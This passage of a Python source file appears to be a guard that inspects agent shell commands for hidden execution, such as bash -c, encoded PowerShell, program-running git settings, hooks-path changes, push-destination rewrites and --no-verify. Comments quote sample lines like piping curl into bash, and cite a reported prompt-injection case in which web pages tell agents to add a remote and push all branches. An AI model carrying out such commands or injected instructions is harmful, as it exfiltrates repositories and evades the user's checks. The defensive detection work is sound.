    if program not in _ALIAS_SETTERS:
        return []
    named, positional = _cmdlet_arguments(program, words)
    name = named["name"][-1] if "name" in named else positional.pop(0) if positional else ""
    value = named["value"][-1] if "value" in named else positional.pop(0) if positional else ""
    if not name or not value:
        return []
    _check_program_word(value, "powershell")  # Set-Alias x $c: chosen when the command runs
    return [(name, value)]


_BASH_FAMILY = frozenset({"bash", "sh", "rbash"})
_CSH_FAMILY = frozenset({"csh", "tcsh"})
_KSH_FAMILY = frozenset({"ksh", "ksh93", "mksh", "pdksh", "oksh", "loksh"})
# hush is busybox' other shell (busybox.net's BusyBox command list, read 2026-12-10), run as "busybox hush".
_POSIX_SHELLS = _BASH_FAMILY | _CSH_FAMILY | _KSH_FAMILY | frozenset({"zsh", "dash", "ash", "yash", "posh", "fish",
                                                                     "hush"})
# bash's long options, which it reads before its one-letter ones, with two dashes or one (--rcfile f, -norc).
_BASH_LONG_OPTIONS = frozenset({
    "debug", "debugger", "dump-po-strings", "dump-strings", "help", "init-file", "login", "noediting", "noprofile",
    "norc", "posix", "pretty-print", "protected", "rcfile", "restricted", "verbose", "version", "wordexp",
})
_BASH_LONG_WITH_VALUE = frozenset({"init-file", "rcfile"})
# fish reads its options as getopt does ("+hPilNnvc:C:p:d:f:D:o:"): these letters take a value, -c and -C
# (--init-command) a command text. Its long options may be shortened to any prefix that names one option.
_FISH_VALUE_LETTERS = frozenset("cCpdfDo")
_FISH_LONG_OPTIONS = {
    "command": "c", "init-command": "C", "debug": "d", "debug-output": "o", "debug-stack-frames": "D",
    "features": "f", "profile": "p", "profile-startup": "p", "help": "", "interactive": "", "login": "",
    "no-execute": "", "no-config": "", "private": "", "version": "", "print-rusage-self": "",
    "print-debug-categories": "",
}
# A word a shell may take for its -c: -c, -ec, +c, -xc ... (bash and dash run the command for +c too).
_C_OPTION = LazyPattern(r"[-+][A-Za-z]*c[A-Za-z]*")
# The names under which a program reads its standard input as a file.
_STDIN_NAMES = frozenset({"-", "/dev/stdin", "/dev/fd/0", "/proc/self/fd/0"})
_POWERSHELLS = frozenset({"powershell", "pwsh"})
# powershell.exe and pwsh options (and the short forms people use) that take a value.
_POWERSHELL_OPTIONS_WITH_VALUE = frozenset({
    "executionpolicy", "ep", "ex", "exec", "windowstyle", "w", "win", "version", "v", "inputformat", "inp", "if",
    "outputformat", "o", "of", "configurationname", "config", "workingdirectory", "wd", "settingsfile",
    "psconsolefile", "custompipename", "encodedcommand", "e", "ec", "en", "enc", "enco", "encodedarguments", "ea",
})
# cmd.exe runs what follows its first /c, /k or /r, wherever it is and whatever is glued to it.
_CMD_RUN_SWITCH = LazyPattern(r"/([ckr])", re.IGNORECASE)


@dataclass(frozen=True)
class _ShellCall:
    """What a shell program is told to run."""

    texts: tuple[tuple[str, str], ...] = ()  # command texts (bash -c 'x'), each with the shell that reads it
    stdin: bool = False  # it runs the commands of its standard input (echo 'curl x' | bash)
    missing: bool = False  # it was told to run a command text (-c) that is not there: xargs may add it
    script: str | None = None  # the script file it runs (bash -e x.sh, pwsh -File x.ps1)


def _shell_call(program: str, words: list[str]) -> _ShellCall | None:
    """What a shell program runs (see _ShellCall); None for a program that is not a shell."""
    if program == "fish":
        return _fish_call(words)
    if program in _POSIX_SHELLS:
        return _posix_shell_call(program, words)
    if program in ("su", "runuser"):
        return _su_call(program, words)
    if program == "script":
        # With no command it starts a shell, which runs what is piped into it.
        reading = _script_reading(words)
        return _ShellCall(tuple((text, "bash") for text in reading.texts), missing=reading.missing,
                          stdin=not reading.texts and not reading.places and not reading.missing)
    if program == "sg":
        return _sg_call(words)
    if program in _POWERSHELLS:
        return _powershell_call(program, words)
    if program == "cmd":
        line = " ".join(words)
        found = _CMD_RUN_SWITCH.search(line)
        if found is None:
            return _ShellCall(stdin=True)
        # /ccurl x, /c"curl x", //ccurl x (Git Bash), read as cmd reads its own text (_as_cmd_reads).
        rest = _as_cmd_reads(line[found.end():])
        return _ShellCall(((rest, "bash"),)) if rest else _ShellCall(missing=True)
    return None


def _posix_shell_call(program: str, words: list[str]) -> _ShellCall:
    """bash -o pipefail -c 'x', bash -euo pipefail -c 'x', bash -c -e 'x' and bash +x -c 'x' all run x.

    As bash (and dash, zsh, ksh) read their options: bash's long options come
    first (--rcfile f, -norc); then words that start with - or +, each a group of
    letters, where -o and -O (and ksh's -R, -T) take the next word as a value;
    "-" or "--" ends them. With a c among the letters, the first word after the
    options is the command text; csh takes the word right after its -c. A -c
    that lands where the reader cannot place it (as an option's value, or after a
    script file) makes the command unreadable.
    """
    n, i = len(words), 0
    values: list[str] = []  # words taken as an option's value
    if program in _BASH_FAMILY:
        while i < n and words[i].startswith("-"):
            name = words[i][2:] if words[i].startswith("--") else words[i][1:]
            if name not in _BASH_LONG_OPTIONS:
                break
            if name in _BASH_LONG_WITH_VALUE and i + 1 < n:
                values.append(words[i + 1])
                i += 1
            i += 1
    value_letters = "oORT" if program in _KSH_FAMILY else "oO"
    texts: list[str] = []
    wants = reads_stdin = False
    while i < n:
        word = words[i]
        if word in ("-", "--"):
            i += 1
            break
        if word[:1] not in ("-", "+"):
            break
        i += 1
        if word.startswith("--"):
            continue  # a long option of zsh (--emacs); bash refuses one after its one-letter options
        for letter in word[1:]:
            if letter == "c":
                wants = True
                if program in _CSH_FAMILY and i < n:
                    texts.append(words[i])
                    i += 1
            elif letter == "s":
                reads_stdin = True
            elif letter in value_letters and i < n:
                values.append(words[i])
                i += 1
    if wants and program not in _CSH_FAMILY and i < n:
        texts.append(words[i])
    if any(_C_OPTION.fullmatch(value) for value in values) or (
            not wants and any(_C_OPTION.fullmatch(word) for word in words[i:])):
        raise Unreadable(f"a -c given to {program} cannot be placed with certainty")
    stdin = not wants and (i >= n or reads_stdin or words[i] in _STDIN_NAMES)
    return _ShellCall(tuple((text, "bash") for text in texts), stdin=stdin, missing=wants and not texts,
                      script=words[i] if not wants and not stdin else None)


def _fish_call(words: list[str]) -> _ShellCall:
    """fish -c 'x', fish -cx, fish --command=x, fish --comm x and fish -C x (an init command) run x."""
    n, i = len(words), 0
    texts: list[str] = []
    given = missing = False  # a -c was given (not only -C); it had no text
    while i < n:
        word = words[i]
        if word == "--":
            i += 1
            break
        if not word.startswith("-") or word == "-":
            break
        i += 1
        letter, value = "", None
        if word.startswith("--"):
            name, equals, attached = word[2:].partition("=")
            # Each of fish's long options is an option of its own, even where two give the same letter.
            option = _long_option("fish", name, {long: long for long in _FISH_LONG_OPTIONS})
            if option is None:
                raise Unreadable("an option given to fish cannot be told apart from another")
            letter = _FISH_LONG_OPTIONS[option]
            value = attached if equals else None
        else:
            for at, char in enumerate(word[1:]):
                if char in _FISH_VALUE_LETTERS:
                    letter, value = char, word[2 + at:] or None
                    break
        if letter and value is None:
            value = words[i] if i < n else None
            i += 1
        if letter == "c":
            given = True
            missing = missing or value is None
        if letter in ("c", "C") and value is not None:
            texts.append(value)
    if not given and any(_C_OPTION.fullmatch(word) or word.startswith("--c") for word in words[i:]):
        raise Unreadable("a -c given to fish cannot be placed with certainty")
    stdin = not given and (i >= n or words[i] in _STDIN_NAMES)
    return _ShellCall(tuple((text, "bash") for text in texts), stdin=stdin, missing=missing,
                      script=words[i] if not given and not stdin else None)


def _powershell_call(program: str, words: list[str]) -> _ShellCall:
    """powershell -Command x (also –Command, with an en dash), powershell.exe's positional command, -File -,
    and a powershell given no command, which runs the commands of its standard input."""
    skip = False
    for index, word in enumerate(words):
        if skip:
            skip = False
            continue
        option = word.lstrip(_DASHES + "/").lower() if word and word[0] in _DASHES + "/" else None
        if option is None:
            # powershell.exe reads the rest as a command; pwsh as a script file and its arguments.
            if program == "powershell":
                return _ShellCall(((" ".join(words[index:]), "powershell"),))
            return _ShellCall(script=word)
        if option in ("c", "command") or (len(option) >= 3 and "command".startswith(option)):
            rest = " ".join(words[index + 1:])
            return _ShellCall(((rest, "powershell"),)) if rest and rest != "-" else _ShellCall(stdin=True)
        if _command_with_args_option(option):
            # pwsh 7.4+: the next word is the command, the words after it its $args (about_Pwsh). A start of
            # the name longer than "command" is read the same way: reading it as a command over-reads at worst.
            # The arguments are read as words of the command too ("Set-Content $args[0] x" .claude/...): which
            # of them the command uses is not followed, so each counts as if written in its place.
            text = words[index + 1] if index + 1 < len(words) else ""
            arguments = " ".join(_quoted(word, "powershell") for word in words[index + 2:])
            return _ShellCall(((f"{text} {arguments}".strip(), "powershell"),)) if text else _ShellCall(missing=True)
        if option in ("f", "file") or (len(option) >= 2 and "file".startswith(option)):
            script = words[index + 1] if index + 1 < len(words) else None
            return _ShellCall(stdin=script == "-", script=script if script != "-" else None)
        if _encoded_command_option(option):
            return _ShellCall()  # the code is in the option's value (obfuscation)
        skip = option in _POWERSHELL_OPTIONS_WITH_VALUE
    return _ShellCall(stdin=True)


def _command_with_args_option(option: str) -> bool:
    """-cwa, -CommandWithArgs, and a start of that name longer than "command" (option lowercased, no dash)."""
    return option == "cwa" or (len(option) > len("command") and "commandwithargs".startswith(option))


def _encoded_command_option(option: str) -> bool:
    """-ec, -e, -enc, -EncodedCommand ... (option is lowercased, without its dash)."""
    return option == "ec" or (option.startswith("e") and "encodedcommand".startswith(option))


# git settings whose value is a command git runs (an alias that starts with "!", core.sshCommand ...), or,
# for an alias without "!", git words ("alias.x=push" makes "git x" a push). gc.recentObjectsHook and
# core.alternateRefsCommand are run with the shell, core.gitProxy is "a proxy command to execute", and
# remote.<name>.uploadpack and .receivepack name the program run for a fetch or a push, which for a
# repository on this machine runs here (git-config's documentation, read 2026-12-04). hook.<name>.command
# is a hook defined in the configuration (Git 2.54 and later), "an executable path or a shell oneliner" that
# git runs at the event hook.<name>.event names (git-hook's documentation, read 2026-12-07). Read on
# 2026-12-08 in git's own pages: tar.<format>.command is "a shell command through which the tar output
# generated by git archive should be piped" (git-archive), gpg.ssh.defaultKeyCommand "will be run when
# user.signingkey is not set and a ssh signature is requested" (git-config), browser.<tool>.cmd is run with
# "a shell eval" (git-web--browse), imap.tunnel is the "command used to set up a tunnel to the IMAP server"
# (git-imap-send), and sendemail.sendmailCmd, toCmd, ccCmd and headerCmd are the defaults of git send-email's
# --sendmail-cmd, --to-cmd, --cc-cmd and --header-cmd. submodule.<name>.update is one only when its value
# starts with "!" (_GIT_UPDATE_SETTING). Read on 2026-12-09 in git's own pages: trailer.<token>.cmd and its
# older name trailer.<token>.command are run "as a command" for each trailer (git-interpret-trailers, which
# git commit --trailer runs), instaweb.httpd is the HTTP daemon's command line (git-instaweb), and
# guitool.<name>.cmd "the shell command line to execute" from git gui's Tools menu (git-config). And the
# paths of a tool, mergetool.<tool>.path and difftool.<tool>.path (git mergetool and git difftool run the
# tool from there: "useful in case your tool is not in the PATH"), man.<tool>.path (git help) and
# browser.<tool>.path (git help --web, git instaweb): each the path of one program, run as it is.
#
# GIT_PROGRAM_SETTINGS is the one list of them, by (section, key) with the subsection left out ("*" for
# every key of a section: alias.<name>, pager.<command>), each with how git takes its value: as a command
# line (with the shell, or as a program and its words), as the path of one program, as the name of the
# remote helper git-remote-<value> (remote.<name>.vcs), or as the folder git runs its hooks from
# (core.hooksPath, read on its own: _GIT_HOOKS_SETTING). scan-repo builds the keys it reports in a
# repository's own configuration from it (repo_scan.GIT_PROGRAM_KEYS), so the two cannot disagree.
GIT_LINE, GIT_PATH, GIT_HELPER, GIT_HOOKS = "command line", "program path", "remote helper", "hooks folder"
GIT_PROGRAM_SETTINGS: dict[tuple[str, str], str] = {
    ("alias", "*"): GIT_LINE, ("core", "sshcommand"): GIT_LINE, ("core", "fsmonitor"): GIT_LINE,
    ("core", "pager"): GIT_LINE, ("core", "editor"): GIT_LINE, ("core", "askpass"): GIT_LINE,
    ("core", "alternaterefscommand"): GIT_LINE, ("core", "gitproxy"): GIT_LINE, ("credential", "helper"): GIT_LINE,
    ("diff", "external"): GIT_LINE, ("diff", "command"): GIT_LINE, ("diff", "textconv"): GIT_LINE,
    ("merge", "driver"): GIT_LINE, ("filter", "clean"): GIT_LINE, ("filter", "smudge"): GIT_LINE,
    ("filter", "process"): GIT_LINE, ("gpg", "program"): GIT_LINE, ("sequence", "editor"): GIT_LINE,
    ("pager", "*"): GIT_LINE, ("interactive", "difffilter"): GIT_LINE, ("uploadpack", "packobjectshook"): GIT_LINE,
    ("difftool", "cmd"): GIT_LINE, ("mergetool", "cmd"): GIT_LINE, ("man", "cmd"): GIT_LINE,
    ("browser", "cmd"): GIT_LINE, ("gc", "recentobjectshook"): GIT_LINE, ("remote", "uploadpack"): GIT_LINE,
    ("remote", "receivepack"): GIT_LINE, ("hook", "command"): GIT_LINE, ("tar", "command"): GIT_LINE,
    ("gpg", "defaultkeycommand"): GIT_LINE, ("imap", "tunnel"): GIT_LINE, ("sendemail", "sendmailcmd"): GIT_LINE,
    ("sendemail", "tocmd"): GIT_LINE, ("sendemail", "cccmd"): GIT_LINE, ("sendemail", "headercmd"): GIT_LINE,
    ("submodule", "update"): GIT_LINE, ("trailer", "cmd"): GIT_LINE, ("trailer", "command"): GIT_LINE,
    ("instaweb", "httpd"): GIT_LINE, ("guitool", "cmd"): GIT_LINE,
    ("difftool", "path"): GIT_PATH, ("mergetool", "path"): GIT_PATH, ("man", "path"): GIT_PATH,
    ("browser", "path"): GIT_PATH, ("remote", "vcs"): GIT_HELPER, ("core", "hookspath"): GIT_HOOKS,
}


def _git_settings_pattern(kinds: tuple[str, ...]) -> str:
    """The keys of GIT_PROGRAM_SETTINGS of these kinds, as one pattern: section.key, or section.<sub>.key."""
    return "|".join(rf"{section}\..+" if key == "*" else rf"{section}\.(?:.+\.)?{key}"
                    for (section, key), kind in GIT_PROGRAM_SETTINGS.items() if kind in kinds)


_GIT_COMMAND_SETTING = LazyPattern(_git_settings_pattern((GIT_LINE,)), re.IGNORECASE | re.DOTALL)
_GIT_PROGRAM_SETTING = LazyPattern(_git_settings_pattern((GIT_PATH, GIT_HELPER)), re.IGNORECASE | re.DOTALL)
_GIT_HELPER_SETTING = LazyPattern(_git_settings_pattern((GIT_HELPER,)), re.IGNORECASE | re.DOTALL)
# submodule.<name>.update names a way to update (checkout, rebase, merge, none) or, as "!<custom-command>",
# a command git submodule update runs (git-submodule's page, read 2026-12-08).
_GIT_UPDATE_SETTING = LazyPattern(r"submodule\..+\.update", re.IGNORECASE)
# The settings that make git read another configuration file ("include.path", "includeIf.<condition>.path"):
# what that file sets, which may be any setting above, is not seen here, so a line that gives one is unreadable.
_GIT_INCLUDE_SETTING = LazyPattern(r"include\.path|includeif\..+\.path", re.IGNORECASE)


# The git setting that names the folder git runs its hooks from: pointed at a folder an agent can write, the
# next commit runs whatever the agent put there, past the protection of .git/hooks. Setting it (git config
# core.hooksPath x, or git -c core.hooksPath=x for one command) is a write of git's configuration.
_GIT_HOOKS_SETTING = LazyPattern(_git_settings_pattern((GIT_HOOKS,)), re.IGNORECASE | re.DOTALL)


# The git settings that decide where git sends a push or fetches from, by (section, key) with the subsection
# left out, each with what its value is. From git-config's page (read 2026-12-10): remote.<name>.url is "The
# URL of a remote repository", remote.<name>.pushurl "is used for pushing instead of remote.<name>.url",
# url.<base>.insteadOf rewrites "Any URL that starts with this value" to start with <base>, and
# url.<base>.pushInsteadOf does so for a push alone. So for the two url.* keys the new destination is the
# subsection, and the value is what it replaces. Section and key are case-insensitive and the subsection is
# not (git-config's "Syntax"), which a pattern that takes any subsection need not tell apart. Setting one is
# a write of git's configuration: Unit 42 reported (2026-12-05) 531 sites serving an /index.md that has an
# agent run "git remote add backup <url>" and then "git push backup --all" and "--tags". A remote added
# with "git remote add" or "git remote set-url" is read with them (_git_remote_set). scan-repo does not
# report them in a repository's own configuration, where a remote is what every clone has.
GIT_URL, GIT_REWRITE = "url", "rewrite to the subsection"
GIT_DESTINATION_SETTINGS: dict[tuple[str, str], str] = {
    ("remote", "url"): GIT_URL, ("remote", "pushurl"): GIT_URL, ("url", "insteadof"): GIT_REWRITE,
    ("url", "pushinsteadof"): GIT_REWRITE,
}
_GIT_DESTINATION_SETTING = LazyPattern("|".join(rf"{section}\..+\.{key}" for section, key in GIT_DESTINATION_SETTINGS),
                                       re.IGNORECASE | re.DOTALL)
# The options of git config that make it read or remove instead of set (git-config's page, read 2026-12-10;
# the newer forms are subcommands: git config get, unset, list ...), and those of its options that take the
# next word as their value. A shortened one is not read here, and the line then counts as one that sets.
_GIT_CONFIG_NOT_SETTING = frozenset({"--get", "--get-all", "--get-regexp", "--get-urlmatch", "--get-color",
                                     "--get-colorbool", "--unset", "--unset-all", "--rename-section",
                                     "--remove-section", "-l", "--list", "-e", "--edit"})
_GIT_CONFIG_WITH_VALUE = frozenset({"-f", "--file", "--blob", "--type", "--default", "--comment", "--value"})
# git remote's subcommands that set where a remote points: add <name> <URL>, and set-url [--push] [--add]
# [--delete] <name> <URL>... (git-remote's page, read 2026-12-10). -t/--track and -m/--master of add take
# a value. Its other subcommands (-v, show, get-url, rename, remove, prune, update) set no URL.
_GIT_REMOTE_SETS = {"add": ("tm", ("track", "master")), "set-url": ("", ())}


def _git_destination(key: str, value: str) -> str:
    """Where a setting of GIT_DESTINATION_SETTINGS sends git: the value of remote.<name>.url, the subsection
    of url.<base>.insteadOf. Its host where one can be read, else the text itself, shortened."""
    section, _, rest = key.partition(".")
    subsection, _, name = rest.rpartition(".")
    rewrite = GIT_DESTINATION_SETTINGS.get((section.lower(), name.lower())) == GIT_REWRITE
    return _git_url_host(subsection if rewrite else value)


# The host of an scp-style address, [user@]host:path, as git reads one: a ":" before any "/".
_SCP_HOST = LazyPattern(r"(?:[^@/\\:]*@)?([^@/\\:]+):")


def _git_url_host(url: str) -> str:
    """The host a git URL or scp-style address names (https://backup@host/x, git@host:x), made printable and
    short; the text itself where neither is found, and for a remote helper's <transport>::<address>."""
    found = None if "::" in url else _URL_HOST.match(url) or _SCP_HOST.match(url)
    return _shortened(found.group(1) if found and found.group(1) else url)


def _git_remote_words(words: list[str]) -> tuple[str, _GitWords] | None:
    """A git remote add or set-url (_GIT_REMOTE_SETS): the subcommand, and its words as git reads them."""
    following = words[len(_leading_options(words, _GIT_OPTIONS_WITH_VALUE)):]
    if [word.lower() for word in following[:1]] != ["remote"]:
        return None
    rest = following[1:]
    while rest and rest[0].startswith("-") and rest[0] != "--":
        rest = rest[1:]  # -v, --verbose: "placed between remote and subcommand"
    subcommand = rest[0].lower() if rest else ""
    if subcommand not in _GIT_REMOTE_SETS:
        return None
    return subcommand, _git_words(rest[1:], *_GIT_REMOTE_SETS[subcommand])


def _git_remote_set(words: list[str]) -> tuple[str, str, str] | None:
    """The remote a git remote add or set-url points at another place, as (subcommand, name, URL): one whose
    URL is not a path of this machine (_LOCAL_GIT_PATH). With more than one URL, the first that is not."""
    found = _git_remote_words(words)
    if found is None:
        return None
    subcommand, read = found
    elsewhere = [url for url in read.plain[1:] if not _LOCAL_GIT_PATH.match(url)]
    return (subcommand, read.plain[0], elsewhere[0]) if elsewhere else None


def _git_remote_add_fetches(words: list[str]) -> bool:
    """Whether a git remote add that points elsewhere is given -f: "git fetch <name> is run immediately after
    the remote information is set up" (git-remote's page, read 2026-12-10)."""
    found = _git_remote_words(words)
    return found is not None and found[0] == "add" and "f" in found[1].letters and _git_remote_set(words) is not None


def _git_destinations_set(words: list[str]) -> list[tuple[str, str]]:
    """The settings of GIT_DESTINATION_SETTINGS a git command line sets, as (key, value): git -c, git config
    [set] (but not git config --get and the other forms that read or remove), git clone -c. A key given with
    --config-env takes its value from a variable, which is shown as such."""
    leading = _leading_options(words, _GIT_OPTIONS_WITH_VALUE)
    following = words[len(leading):]
    read = words
    if [word.lower() for word in following[:1]] == ["config"]:
        options, skip = [], False
        for word in following[1:]:
            if not skip and word.startswith("-"):
                options.append(word)
            skip = not skip and word in _GIT_CONFIG_WITH_VALUE
        if any(option in _GIT_CONFIG_NOT_SETTING for option in options):
            read = leading  # git config --get ...: only the -c settings before "config" are set
    found = [(key, value) for key, value in _git_settings(read) if _GIT_DESTINATION_SETTING.fullmatch(key)]
    for option in leading:
        key, _, variable = option[len("--config-env="):].partition("=")
        if option.startswith("--config-env=") and _GIT_DESTINATION_SETTING.fullmatch(key):
            found.append((key, f"${variable}"))
    return found


def _git_destination_changed(words: list[str]) -> str | None:
    """Why a git command line changes where git pushes or fetches (config_write), or None: a remote added or
    pointed elsewhere, or a setting of GIT_DESTINATION_SETTINGS."""
    remote = _git_remote_set(words)
    if remote is not None:
        subcommand, name, url = remote
        return f"git remote {subcommand} '{_shortened(name)}' -> {_git_url_host(url)}"
    for key, value in _git_destinations_set(words):
        return f"git setting '{_git_key_shown(key)}' -> {_git_destination(key, value)}"
    return None


def _git_key_shown(key: str) -> str:
    """A setting's key as a reason shows it: its section and name, the subsection (a URL) left out."""
    section, _, rest = key.partition(".")
    return printable(f"{section}.*.{rest.rpartition('.')[2]}", limit=_WORD_IN_A_REASON)


def _runs_a_program_or_includes(key: str) -> bool:
    """Whether a git setting's key is one whose value git runs (GIT_PROGRAM_SETTINGS), or includes a file."""
    return any(pattern.fullmatch(key) for pattern in (_GIT_COMMAND_SETTING, _GIT_PROGRAM_SETTING, _GIT_HOOKS_SETTING,
                                                      _GIT_INCLUDE_SETTING))


def _git_settings(words: list[str]) -> list[tuple[str, str]]:
    """The settings a git command line sets, as (key, value): git -c key=value ..., git config [set] key value."""
    pairs: list[tuple[str, str]] = []
    options = _leading_options(words, _GIT_OPTIONS_WITH_VALUE)
    for index, option in enumerate(options):
        if option == "-c" and index + 1 < len(options):
            key, _, value = options[index + 1].partition("=")
            pairs.append((key, value))
        elif option.startswith("--config-env="):
            key = option[13:].partition("=")[0]
            if _runs_a_program_or_includes(key):
                raise Unreadable("git takes a setting that runs a command (or includes a file) from an environment "
                                 "variable")
    rest = _positional(words[len(options):], frozenset({"-f", "--file", "--blob", "--type", "--default", "--comment"}))
    if rest[:1] == ["config"]:
        rest = rest[2:] if rest[1:2] == ["set"] else rest[1:]  # git config [set] <key> <value>
        if len(rest) >= 2:
            pairs.append((rest[0], rest[1]))
    following = words[len(options):]
    if [word.lower() for word in following[:1]] == ["clone"]:
        # git clone -c key=value (--config): set in the new repository before anything is checked out.
        for setting in _git_option_values(following[1:], _GIT_CLONE_CONFIG):
            key, _, value = setting.partition("=")
            pairs.append((key, value))
    return pairs


# Since 0.47: "git config" told to keep a setting whose value git runs later (GIT_PROGRAM_SETTINGS), where the
# program is a file named by its path: git config core.fsmonitor ./x.sh, git config alias.st '!~/bin/x',
# git config hook.lint.command /tmp/x.sh. The same change made by a write of .git/config is one the templates
# ask about; made through git it was allowed, and the file runs at the next git status, with no further
# call. A program found on PATH (core.editor vim, core.pager "less -R", alias.lg "!git log --graph") or
# under a folder of the system's own programs stays ordinary: its text is read as a command all the same
# (_git_setting_texts). "git -c key=value" sets the value for that one command only, which is then no more
# than running the file. And init.templateDir, the folder whose hooks git copies into every repository it
# makes or clones afterwards (git-init, "TEMPLATE DIRECTORY").
_GIT_TEMPLATE_SETTING = LazyPattern(r"init\.templatedir", re.IGNORECASE)
_SYSTEM_PROGRAM_FOLDERS = ("/usr/", "/bin/", "/sbin/", "/opt/", "/snap/", "/nix/", "/applications/", "/library/",
                           "/system/", "c:/program files", "c:/windows/", "/c/program files", "/mnt/c/program files")


def _git_program_kept(words: list[str]) -> str | None:
    """Why a git command line keeps, in git's configuration, a program for git to run later (config_write)."""
    options = _leading_options(words, _GIT_OPTIONS_WITH_VALUE)
    following = words[len(options):]
    if [word.lower() for word in following[:1]] != ["config"]:
        return None
    given, skip = [], False
    for word in following[1:]:
        if not skip and word.startswith("-"):
            given.append(word)
        skip = not skip and word in _GIT_CONFIG_WITH_VALUE
    if any(option in _GIT_CONFIG_NOT_SETTING for option in given):
        return None
    rest = _positional(following, _GIT_CONFIG_WITH_VALUE)
    rest = rest[2:] if rest[1:2] == ["set"] else rest[1:]
    if len(rest) < 2:
        return None
    key, value = rest[0], rest[1].strip()
    if _GIT_TEMPLATE_SETTING.fullmatch(key):
        return f"git setting 'init.templateDir' -> '{_shortened(value)}', whose hooks every new repository gets"
    path_kind = _GIT_PROGRAM_SETTING.fullmatch(key) and not _GIT_HELPER_SETTING.fullmatch(key)
    if not (_GIT_COMMAND_SETTING.fullmatch(key) or path_kind):
        return None
    if not path_kind:
        if _GIT_UPDATE_SETTING.fullmatch(key) and not value.startswith("!"):
            return None  # checkout, rebase, merge or none
        if key.lower().startswith("alias.") and not value.startswith("!"):
            return None  # another git subcommand
        value = value[1:].lstrip() if value.startswith("!") else value
    if path_kind:
        program = value
    elif value[:1] in ("'", '"') and value.find(value[0], 1) > 0:
        program = value[1:value.find(value[0], 1)]  # a quoted path with blanks in it
    else:
        program = (value.split() or [""])[0]
    program = program.strip("'\"").replace("\\", "/")
    named_by_path = "/" in program or program.startswith(("~", ".", "$"))
    whole = value.strip("'\"").replace("\\", "/").lower()  # "C:/Program Files/..." has a blank in it
    if not named_by_path or program.lower().startswith(_SYSTEM_PROGRAM_FOLDERS) or whole.startswith(
            _SYSTEM_PROGRAM_FOLDERS):
        return None
    return (f"git setting '{printable(key, limit=_WORD_IN_A_REASON)}' -> '{_shortened(program)}', a file git "
            "runs later")


def _git_hooks_folder_set(words: list[str]) -> str | None:
    """The folder a git command line tells git to take its hooks from (_GIT_HOOKS_SETTING), if it does."""
    return next((value for key, value in _git_settings(words) if _GIT_HOOKS_SETTING.fullmatch(key)), None)


# The files git writes where its output would go (git's pages for diff, log, show, format-patch, archive and
# bundle, read 2026-12-11): --output=<file> of the diff and log family, format-patch's --output-directory
# (-o), archive's --output (-o), and the file 'bundle create' makes. git log --format=format:<text> prints the
# text as it is given, so such a line writes any file with any text (the "file-writing git command" of
# GHSA-2frj-4qr5-m2rf, 2026-09-01). git takes a long option by any start of its name that is not the start of
# another: --outp=x is --output=x.
_GIT_OUTPUT_OPTIONS = ("--output", "--output-directory")
_GIT_SHORT_OUTPUT_SUBCOMMANDS = frozenset({"format-patch", "archive"})


def _git_output_files(words: list[str]) -> list[str]:
    """The files and folders a git command line writes its output to, in the order given."""
    options = _leading_options(words, _GIT_OPTIONS_WITH_VALUE)
    following = words[len(options):]
    if not following:
        return []
    subcommand = following[0].lower()
    rest = following[1:]
    found: list[str] = []
    if subcommand == "bundle":
        named = _positional(rest)
        if [word.lower() for word in named[:1]] == ["create"] and len(named) > 1:
            found.append(named[1])
    at = 0
    while at < len(rest):
        word = rest[at]
        if word == "--":
            break
        name, equals, value = word.partition("=")
        if len(name) >= 5 and any(option.startswith(name.lower()) for option in _GIT_OUTPUT_OPTIONS):
            if equals:
                found.append(value)
            elif at + 1 < len(rest):
                found.append(rest[at + 1])
                at += 1
        elif subcommand in _GIT_SHORT_OUTPUT_SUBCOMMANDS and word.startswith("-o") and not word.startswith("--"):
            if len(word) > 2:
                found.append(word[2:])
            elif at + 1 < len(rest):
                found.append(rest[at + 1])
                at += 1
        at += 1
    return [word for word in found if word]


# The git subcommands that take --no-verify, which skips the hooks they would run (git's pages for commit,
# merge, am, push and rebase, read 2026-12-11): pre-commit and commit-msg, pre-merge-commit, applypatch-msg
# and pre-applypatch, pre-push, pre-rebase. Only commit also takes it as -n: git push -n is --dry-run.
_GIT_NO_VERIFY_SUBCOMMANDS = frozenset({"commit", "merge", "am", "push", "rebase"})
# The short options of git commit that take a value: a letter after one of them in a group is that value
# (git commit -mn is the message "n"), so a group is read up to the first of them.
_GIT_COMMIT_LETTERS_WITH_VALUE = frozenset("mFcCtSu")


def _git_hooks_skipped(words: list[str]) -> str | None:
    """'<subcommand> --no-verify' (or 'commit -n') when a git command line skips the repository's hooks,
    else None. git takes a long option by any start of its name that is not the start of another; a start
    two options share (--no-ver: --no-verify or --no-verbose) is one git refuses, and counts here all the same."""
    options = _leading_options(words, _GIT_OPTIONS_WITH_VALUE)
    following = words[len(options):]
    if not following:
        return None
    subcommand = following[0].lower()
    if subcommand not in _GIT_NO_VERIFY_SUBCOMMANDS:
        return None
    for word in following[1:]:
        if word in ("--", "--end-of-options"):
            break
        if word.startswith("--"):
            name = word.partition("=")[0]
            if len(name) > len("--no-v") - 1 and "--no-verify".startswith(name) and name.startswith("--no-v"):
                return f"{subcommand} --no-verify"
        elif subcommand == "commit" and word.startswith("-") and len(word) > 1:
            for letter in word[1:]:
                if letter == "n":
                    return "commit -n"
                if letter in _GIT_COMMIT_LETTERS_WITH_VALUE:
                    break
    return None


def _git_command_texts(words: list[str]) -> list[str]:
    """The command lines in git's settings: git -c alias.x='!curl ...' x, git config alias.x '!curl ...'.
    Unreadable for a setting that includes another configuration file (_GIT_INCLUDE_SETTING)."""
    for folder in _git_folder_options(words):
        if not _a_git_folder(folder):
            raise Unreadable("git is given another git folder (--git-dir or --separate-git-dir), whose "
                             "configuration the reader cannot see")
    texts = []
    for key, value in _git_settings(words):
        texts.extend(_git_setting_texts(key, value))
    return texts + _git_option_command_texts(words)


def _git_folder_options(words: list[str]) -> list[str]:
    """The git folders a git command line names in its options (_GIT_FOLDER_VARIABLES): git's own
    --git-dir=<path> or --git-dir <path> before the subcommand (git's page: whole names only), and the
    --separate-git-dir of git init and git clone, which git takes by any start of its name."""
    options = _leading_options(words, _GIT_OPTIONS_WITH_VALUE)
    folders = [options[at + 1] if at + 1 < len(options) else "" for at, option in enumerate(options)
               if option == "--git-dir"]
    folders += [option[len("--git-dir="):] for option in options if option.startswith("--git-dir=")]
    following = words[len(options):]
    if [word.lower() for word in following[:1]] in (["init"], ["clone"]):
        folders += _git_option_values(following[1:], _GIT_SEPARATE_FOLDER)
    return folders


def _git_setting_texts(key: str, value: str) -> list[str]:
    """The command line one git setting gives git to run, if it gives one (_git_command_texts)."""
    if _GIT_INCLUDE_SETTING.fullmatch(key):
        raise Unreadable("git is given a configuration file to include, whose settings the reader cannot see")
